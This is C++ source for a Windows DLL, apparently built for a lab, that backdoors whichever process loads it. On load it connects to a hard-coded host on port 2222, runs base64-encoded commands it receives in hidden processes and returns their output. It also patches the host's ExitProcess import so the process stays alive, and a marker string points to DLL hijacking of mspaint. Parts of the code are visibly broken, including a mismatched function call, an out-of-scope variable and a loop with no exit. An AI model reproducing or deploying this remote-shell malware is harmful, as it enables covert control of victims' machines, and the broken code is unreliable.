
#include <cassert>
#include <cstddef>
#include <processthreadsapi.h>
#include <stdio.h>
#include <string.h>
#include <stringapiset.h>
#include <windows.h>
#include <winnls.h>
#include <winsock2.h>
#include <ws2tcpip.h>

const size_t MAX_SIZE = 1000000;
static const char TAB[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char obuf[MAX_SIZE];
static char cbuf[MAX_SIZE];
static const char IP_BUFFER[45] = "192.168.50.59";
static const char *MARK = "CAND:mspaint_winmm:";

static int b64val(char c) {
  if (c >= 'A' && c <= 'Z')
    return c - 'A';
  if (c >= 'a' && c <= 'z')
    return c - 'a' + 26;
  if (c >= '0' && c <= '9')
    return c - '0' + 52;
  if (c == '+')
    return 62;
  if (c == '/')
    return 63;
  return -1;
}
static int b64dec(const char *in, char *out, int max) {
  int v = 0, bits = 0, n = 0;
  for (const char *p = in; *p && n < max; ++p) {
    if (*p == '=')
      break;
    int x = b64val(*p);
    if (x < 0)
      continue;
    v = (v << 6) | x;
    bits += 6;
    if (bits >= 8) {
      bits -= 8;
      out[n++] = (char)((v >> bits) & 255);
    }
  }
  out[n] = 0;
  return n;
}
static int b64enc(const char *in, int len, char *out) {
  int v = 0, bits = 0, n = 0;
  for (int i = 0; i < len; ++i) {
    v = (v << 8) | (unsigned char)in[i];
    bits += 8;
    while (bits >= 6) {
      bits -= 6;
      out[n++] = TAB[(v >> bits) & 63];
    }
  }
  if (bits)
    out[n++] = TAB[(v << (6 - bits)) & 63];
  while (n % 4)
    out[n++] = '=';
  out[n] = 0;
  return n;
}
static int sendall(SOCKET s, const char *d, int len) {
  int n = 0;
  while (n < len) {
    int r = send(s, d + n, len - n, 0);
    if (r <= 0)
      return 0;
    n += r;
  }
  return 1;
}
struct ReaderArg {
  HANDLE h;
  char *buf;
  int *len;
  int max;
};
static DWORD WINAPI reader(LPVOID p) {
  ReaderArg *a = (ReaderArg *)p;
  DWORD n;
  while (*a->len < a->max - 1 &&
         ReadFile(a->h, a->buf + *a->len, (DWORD)(a->max - *a->len - 1), &n,
                  NULL) &&
         n)
    *a->len += (int)n;
  a->buf[*a->len] = 0;
  return 0;
}

static void runcmd(const char *cmd, int cmdLen, char out[MAX_SIZE]) {
  assert(cmdLen < MAX_SIZE);
  char outS[MAX_SIZE], errS[MAX_SIZE];
  int outL = 0, errL = 0;
  SECURITY_ATTRIBUTES pipeAttrs;
  ZeroMemory(&pipeAttrs, sizeof(pipeAttrs));
  pipeAttrs.nLength = sizeof(pipeAttrs);
  pipeAttrs.bInheritHandle = TRUE;
  HANDLE stdinW =
      CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                  &pipeAttrs, OPEN_EXISTING, 0, NULL);
  HANDLE outR, stdoutW, errR, stderrW;
  if (!CreatePipe(&outR, &stdoutW, &pipeAttrs, 0) ||
      !CreatePipe(&errR, &stderrW, &pipeAttrs, 0)) {
    snprintf(out, MAX_SIZE, "ERROR: pipe %lu", (unsigned long)GetLastError());
    return;
  }

  // Allows children processes to inherit the pipe handles.
  SetHandleInformation(outR, HANDLE_FLAG_INHERIT, 0);
  SetHandleInformation(errR, HANDLE_FLAG_INHERIT, 0);

  PROCESS_INFORMATION processInfo;
  STARTUPINFOW startupInfo;
  {
    startupInfo.cb = sizeof(startupInfo);
    startupInfo.dwFlags = STARTF_USESTDHANDLES;
    startupInfo.hStdInput = stdinW;
    startupInfo.hStdOutput = stdoutW;
    startupInfo.hStdError = stderrW;
  }

  wchar_t full[MAX_SIZE];
  int wlen = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, cmd, -1, full,
                                 MAX_SIZE);

  if (!CreateProcessW(NULL, full, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL,
                      NULL, &startupInfo, &processInfo)) {

    snprintf(out, MAX_SIZE, "ERROR: createproc %lu",
             (unsigned long)GetLastError());

    CloseHandle(outR);
    CloseHandle(errR);
    CloseHandle(stdoutW);
    CloseHandle(stderrW);
    CloseHandle(stdinW);
    return;
  } else {
    CloseHandle(stdoutW);
    CloseHandle(stderrW);
    CloseHandle(stdinW);
  }

  ReaderArg outReaderArg = {
      .h = outR, .buf = outS, .len = &outL, .max = sizeof(outS)};
  HANDLE outThread = CreateThread(NULL, 0, reader, &outReaderArg, 0, NULL);

  ReaderArg errReaderArg = {
      .h = errR, .buf = errS, .len = &errL, .max = sizeof(errS)};
  HANDLE errThread = CreateThread(NULL, 0, reader, &errReaderArg, 0, NULL);

  while (true) {
    DWORD w = WaitForSingleObject(processInfo.hProcess, 100);
    int n = snprintf(out, MAX_SIZE, "%s", MARK);
    if (w == WAIT_TIMEOUT) {
      TerminateProcess(processInfo.hProcess, 1);
      WaitForSingleObject(processInfo.hProcess, 2000);
      n += snprintf(out + n, MAX_SIZE - n - 1, "TIMEOUT\n");
    }
    WaitForSingleObject(outThread, 2000);
    WaitForSingleObject(errThread, 2000);
  }
  n += snprintf(out + n, MAX_SIZE - n - 1, "%s\n--stderr--\n%s", outS, errS);
  CloseHandle(processInfo.hProcess);
  CloseHandle(processInfo.hThread);
  CloseHandle(outThread);
  CloseHandle(errThread);
}

static void session(void) {
  SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a;
  memset(&a, 0, sizeof(a));
  a.sin_family = AF_INET;
  a.sin_port = htons(2222);
  InetPtonA(AF_INET, IP_BUFFER, &a.sin_addr);
  if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) {
    closesocket(s);
    return;
  }
  sendall(s, "ocbridge-lab-2026\n", 18);
  static char line[140000];
  for (;;) {
    int n = 0;
    char ch;
    int r;
    while (n < (int)sizeof(line) - 1) {
      r = recv(s, &ch, 1, 0);
      if (r <= 0) {
        closesocket(s);
        return;
      }
      if (ch == '\n')
        break;
      if (ch != '\r')
        line[n++] = ch;
    }
    line[n] = 0;
    if (!n)
      continue;
    int cmdLen = b64dec(line, cbuf, sizeof(cbuf) - 1);
    if (!cmdLen)
      continue;
    cbuf[cmdLen] = 0;
    runcmd(cbuf, cmdLen, obuf, sizeof(obuf));
    int olen = (int)strlen(obuf);
    static char enc[1200000];
    int elen = b64enc(obuf, olen, enc);
    enc[elen++] = '\n';
    if (!sendall(s, enc, elen)) {
      closesocket(s);
      return;
    }
  }
}
static DWORD WINAPI worker(LPVOID) {
  WSADATA w;
  WSAStartup(MAKEWORD(2, 2), &w);
  for (;;) {
    session();
    Sleep(2000);
  }
  return 0;
}

extern "C" __declspec(dllexport) void stub(void) {}

static HANDLE g_worker = NULL;
static void WINAPI NoExit(UINT code) {
  (void)code;
  if (g_worker)
    WaitForSingleObject(g_worker, INFINITE);
}
static void hook_exit(HMODULE host) {
  PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)host;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE)
    return;
  PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE *)host + dos->e_lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE)
    return;
  DWORD sz =
      nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;
  if (!sz)
    return;
  PIMAGE_IMPORT_DESCRIPTOR imp =
      (PIMAGE_IMPORT_DESCRIPTOR)((BYTE *)host +
                                 nt->OptionalHeader
                                     .DataDirectory
                                         [IMAGE_DIRECTORY_ENTRY_IMPORT]
                                     .VirtualAddress);
  for (; imp->Name; imp++) {
    PIMAGE_THUNK_DATA first =
        (PIMAGE_THUNK_DATA)((BYTE *)host + imp->FirstThunk);
    PIMAGE_THUNK_DATA orig =
        imp->OriginalFirstThunk
            ? (PIMAGE_THUNK_DATA)((BYTE *)host + imp->OriginalFirstThunk)
            : first;
    for (DWORD i = 0; first[i].u1.Function; i++) {
      if (IMAGE_ORDINAL64(orig[i].u1.Ordinal))
        continue;
      PIMAGE_IMPORT_BY_NAME ibn =
          (PIMAGE_IMPORT_BY_NAME)((BYTE *)host + orig[i].u1.AddressOfData);
      if (!strcmp((const char *)ibn->Name, "ExitProcess")) {
        DWORD oldp;
        if (VirtualProtect(&first[i].u1.Function, sizeof(ULONG_PTR),
                           PAGE_READWRITE, &oldp)) {
          first[i].u1.Function = (ULONG_PTR)NoExit;
          VirtualProtect(&first[i].u1.Function, sizeof(ULONG_PTR), oldp, &oldp);
        }
        return;
      }
    }
  }
}

BOOL APIENTRY DllMain(HMODULE mod, DWORD reason, LPVOID) {
  if (reason == DLL_PROCESS_ATTACH) {
    DisableThreadLibraryCalls(mod);
    g_worker = CreateThread(0, 0, worker, 0, 0, 0);
    hook_exit(GetModuleHandle(NULL));
  }
  return TRUE;
}
